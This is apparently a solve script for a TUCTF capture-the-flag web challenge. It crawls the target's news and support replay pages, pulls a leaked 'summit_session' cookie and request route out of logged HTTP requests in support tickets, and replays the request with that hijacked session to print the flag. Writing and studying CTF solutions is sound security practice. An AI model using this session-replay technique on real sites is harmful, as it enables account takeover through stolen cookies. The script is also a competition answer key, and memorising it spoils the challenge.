import html
import os
import re
import urllib.request


def get_base_url():
    url = os.environ.get("CTF_TARGET_URL") or os.environ.get("TARGET_URL")
    if url:
        return url.rstrip("/")
    host = os.environ.get("CTF_HOST")
    if host:
        port = os.environ.get("CTF_PORT")
        scheme = "https" if port == "443" else "http"
        if port:
            return f"{scheme}://{host}:{port}"
        return f"{scheme}://{host}"
    chal_dir = os.environ.get("CTF_CHALLENGE_DIR")
    if chal_dir:
        readme = os.path.join(chal_dir, "challenge", "README.md")
        if os.path.isfile(readme):
            with open(readme, "r", encoding="utf-8") as fh:
                m = re.search(r"(https?://[^\s`\)]+)", fh.read())
                if m:
                    return m.group(1).rstrip("/")
    return "https://supersync.tuctf.com"


def fetch_text(base_url, path, cookie=None):
    headers = {"User-Agent": "Mozilla/5.0"}
    if cookie:
        headers["Cookie"] = cookie
    req = urllib.request.Request(base_url + path, headers=headers)
    with urllib.request.urlopen(req, timeout=15) as resp:
        return resp.read().decode("utf-8", errors="replace")


def discover_replay_path(base_url):
    news_html = fetch_text(base_url, "/news")
    for article_path in re.findall(r'href="(/news/[^"]+)"', news_html):
        article_html = fetch_text(base_url, article_path)
        m = re.search(r"(/support/replay)", article_html)
        if m:
            return m.group(1)
    return "/support/replay"


def solve():
    base_url = get_base_url()
    replay_path = discover_replay_path(base_url)
    replay_html = fetch_text(base_url, replay_path)
    ticket_paths = re.findall(r'href="(/support/replay/ticket/\d+)"', replay_html)
    for ticket_path in ticket_paths:
        ticket_html = html.unescape(fetch_text(base_url, ticket_path))
        for block in re.findall(r"<pre>(.*?)</pre>", ticket_html, flags=re.DOTALL):
            cookie_match = re.search(r"Cookie:\s*(summit_session=[^\s\r\n]+)", block)
            route_match = re.search(r"^(?:GET|POST)\s+(/\S+)\s+HTTP/", block, flags=re.MULTILINE)
            if cookie_match and route_match:
                page = fetch_text(base_url, route_match.group(1), cookie=cookie_match.group(1))
                flag_match = re.search(r"(TUCTF\{[^}]+\})", page)
                if flag_match:
                    print(flag_match.group(1))
                    return 0
    raise RuntimeError("Flag not found")


if __name__ == "__main__":
    raise SystemExit(solve())
